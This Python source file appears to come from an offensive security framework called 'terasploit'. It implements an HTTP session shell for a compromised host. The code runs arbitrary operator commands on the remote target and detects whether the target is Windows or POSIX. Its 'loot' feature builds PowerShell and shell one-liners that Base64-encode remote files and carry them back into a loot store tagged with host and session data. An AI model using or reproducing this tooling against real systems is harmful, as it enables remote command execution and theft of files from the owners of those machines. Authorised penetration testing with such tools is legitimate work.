import base64
import binascii
import shlex
import subprocess
import sys
from pathlib import Path

from terasploit.ui.printf import (
    blank_line,
    error,
    info,
    print_line,
    section,
    warning,
)
from terasploit.ui.record import recorder


class HttpShell:
    """Provide a command-oriented console for HTTP-backed sessions."""

    def __init__(self, session, session_registry_fn=None, loot_manager=None):
        self._session = session
        self._registry_fn = session_registry_fn or (lambda: {})
        self._loot_manager = loot_manager
        self._running = False
        self._platform = "posix"
        self._prompt = "remote$ "

    @property
    def _is_windows(self):
        """Check whether the remote platform is Windows."""
        return self._platform == "windows"

    @staticmethod
    def _endpoint(transport):
        """Return the remote transport endpoint."""
        address = getattr(transport, "addr", None)
        if address:
            return address[0], address[1]

        return (
            getattr(transport, "host", "unknown"),
            getattr(transport, "port", 0),
        )

    def interact(self):
        """Start the request/response command loop."""
        if not self._session.runtime.alive:
            error(f"Session {self._session.session_id} is no longer alive.")
            return

        host, port = self._endpoint(self._session.transport)

        self._detect_platform()
        self._prompt = self._get_prompt()

        info(f"Session {self._session.session_id} opened (HTTP)")
        info(f"Target: {host}:{port}")
        info(f"Platform: {self._platform}")
        info("Type 'help' for available commands. Use 'background' to detach.")
        blank_line()

        self._running = True
        while self._running and self._session.runtime.alive:
            try:
                command = input(self._prompt).strip()
            except EOFError:
                self._running = False
                break
            except KeyboardInterrupt:
                blank_line()
                continue
            if not command:
                continue

            recorder.write_input(f"{self._prompt}{command}")
            self._handle_command(command)

    def _detect_platform(self):
        """Detect the remote operating system."""
        try:
            output = self._execute_remote("echo %OS%").decode("utf-8", errors="replace").strip()
            if output.lower() == "windows_nt":
                self._platform = "windows"
                return self._platform

            output = self._execute_remote("uname -s").decode("utf-8", errors="replace").strip()
            self._platform = "posix"
        except Exception:
            self._platform = "posix"

        return self._platform

    def _get_prompt(self):
        """Retrieve the remote working directory and build the prompt."""
        command = "cd" if self._is_windows else "pwd"
        try:
            directory = self._execute_remote(command).decode("utf-8", errors="replace").strip()
        except Exception:
            directory = ""
        if not directory:
            directory = "remote"

        suffix = ">" if self._is_windows else "$"
        return f"{directory}{suffix} "

    def _execute_remote(self, command):
        """Execute a remote command and return its response bytes."""
        self._session.send_command(command)

        output = self._session.read_output()
        if output is None:
            return b""
        if isinstance(output, bytes):
            return output

        return str(output).encode("utf-8", errors="replace")

    def _parse_args(self, command):
        """Parse command arguments while preserving Windows paths."""
        args = shlex.split(command, posix=not self._is_windows)
        if self._is_windows:
            args = [arg[1:-1] if len(arg) >= 2 and arg[0] == arg[-1] and arg[0] in {"'", '"'} else arg for arg in args]

        return args

    def _format_remote_command(self, args):
        """Reconstruct a remote command from parsed arguments."""
        if self._is_windows:
            return subprocess.list2cmdline(args)

        return shlex.join(args)

    def _handle_command(self, command):
        """Dispatch local shell commands or execute a remote command."""
        name = command.split(None, 1)[0].lower()
        handlers = {
            "background": self._background,
            "bg": self._background,
            "exit": self._exit,
            "quit": self._exit,
            "help": self._help,
            "?": self._help,
            "sessions": self._sessions,
            "clear": self._clear,
        }

        handler = handlers.get(name)
        if handler is not None:
            handler()
            return
        if name == "loot":
            self._loot(command)
            return
        try:
            output = self._execute_remote(command).decode("utf-8", errors="replace")
        except Exception as exc:
            error(f"HTTP command failed: {exc}")
            if not self._session.runtime.alive:
                self._running = False
            return
        if output:
            sys.stdout.write(output)
            if not output.endswith(("\n", "\r")):
                sys.stdout.write("\n")
            if output.endswith("\n"):
                sys.stdout.write("\n")

            sys.stdout.flush()

    def _loot(self, command):
        """Capture command output or retrieve a remote file as loot."""
        try:
            args = self._parse_args(command)
        except ValueError as exc:
            error(f"Invalid loot arguments: {exc}")
            return
        if len(args) > 1 and args[1] in {"--remote", "-r"}:
            self._loot_remote_file(args[2:])
            return
        if len(args) < 3:
            warning("Usage: loot <local_file> <command...> | loot --remote <remote_path> [--name <filename>]")
            return
        if self._loot_manager is None:
            error("Loot storage is unavailable in this session.")
            return

        local_path = Path(args[1]).expanduser()

        artifact_name = local_path.name
        if not artifact_name:
            error("The local output path must include a filename.")
            return

        remote_command = self._format_remote_command(args[2:])
        info(f"Capturing output of '{remote_command}' → {local_path} and loot/{artifact_name}")
        try:
            content = self._execute_remote(remote_command)
            local_path.write_bytes(content)

            self._store_loot(content, artifact_name, source="session", description=remote_command)
        except Exception as exc:
            error(f"Failed to capture command output: {exc}")
            return

        info(f"Saved command output to {local_path}.")

    def _loot_remote_file(self, args):
        """Retrieve a remote file and register it in Loot Manager."""
        if not args:
            warning("Usage: loot --remote <remote_path> [--name <filename>]")
            return
        if self._loot_manager is None:
            error("Loot storage is unavailable in this session.")
            return

        remote_path = args[0]

        artifact_name = Path(remote_path.replace("\\", "/")).name
        if len(args) > 1:
            if len(args) != 3 or args[1] != "--name" or not args[2]:
                warning("Usage: loot --remote <remote_path> [--name <filename>]")
                return
            artifact_name = args[2]
        if not artifact_name:
            error("Unable to determine the remote filename; specify --name.")
            return

        info(f"Collecting remote file '{remote_path}' → loot/{artifact_name}")
        try:
            command = self._build_remote_file_command(remote_path)
            output = self._execute_remote(command).decode("utf-8", errors="replace").strip()
            if "__TERASPLOIT_FILE_ERROR__" in output:
                error(f"Unable to read remote file: {remote_path}")
                return

            encoded = "".join(output.split())
            content = base64.b64decode(encoded, validate=True)

            self._store_loot(
                content,
                artifact_name,
                source="remote_file",
                description=f"Remote file: {remote_path}",
            )
        except (ValueError, binascii.Error) as exc:
            error(f"Failed to decode remote file: {exc}")
            return
        except Exception as exc:
            error(f"Failed to retrieve remote file: {exc}")
            return

        info(f"Remote file saved to loot/{artifact_name}.")

    def _build_remote_file_command(self, remote_path):
        """Build a platform-specific command that Base64-encodes a remote file."""
        if self._is_windows:
            safe_path = remote_path.replace("'", "''")
            script = (
                f"try {{ [Convert]::ToBase64String([IO.File]::ReadAllBytes('{safe_path}')) }} catch {{ Write-Output '__TERASPLOIT_FILE_ERROR__' }}"
            )
            return f'powershell -NoProfile -NonInteractive -Command "{script}"'

        safe_path = shlex.quote(remote_path)
        return f"if [ -f {safe_path} ] && [ -r {safe_path} ]; then base64 < {safe_path}; else printf '%s' '__TERASPLOIT_FILE_ERROR__'; fi"

    def _store_loot(
        self,
        content,
        artifact_name,
        source,
        description,
    ):
        """Store content in Loot Manager with session metadata."""
        if self._loot_manager is None:
            raise RuntimeError("Loot storage is unavailable in this session.")

        host, _ = self._endpoint(self._session.transport)
        metadata = {
            "host": host,
            "session_id": self._session.session_id,
            "module": getattr(self._session, "module", None),
            "source": source,
            "description": description,
            "platform": self._platform,
            "workspace": getattr(self._session, "workspace", None),
        }

        return self._loot_manager.store_bytes(
            content,
            artifact_name,
            **metadata,
        )

    def _background(self):
        """Detach the HTTP shell without closing its session."""
        info(f"Backgrounding session {self._session.session_id}.")
        self._running = False

    def _exit(self):
        """Close the HTTP session and leave the shell."""
        info(f"Closing session {self._session.session_id}.")
        self._session.close()
        self._running = False

    def _help(self):
        """Display HTTP shell commands."""
        section("HTTP session commands")
        print_line("  <command>       Execute a command on the target")
        print_line("  help / ?        Show this help")
        print_line("  background / bg Detach and return to the framework console")
        print_line("  sessions        List active sessions")
        print_line("  loot            Capture command output or retrieve remote files")
        print_line("  clear           Clear the local terminal")
        print_line("  exit / quit     Close this session")
        section("Loot usage")
        print_line("  loot <local_file> <command...>")
        print_line("  loot --remote <remote_path> [--name <filename>]")
        blank_line()

    def _sessions(self):
        """List active sessions and their endpoints."""
        section("Active sessions")

        sessions = self._registry_fn()
        if not sessions:
            print_line("  No active sessions.")
            return

        for session_id, session in sessions.items():
            host, port = self._endpoint(session.transport)
            print_line(f"  {session_id} -> {host}:{port}")

    @staticmethod
    def _clear():
        """Clear the local terminal screen."""
        sys.stdout.write("\x1b[2J\x1b[H")
        sys.stdout.flush()
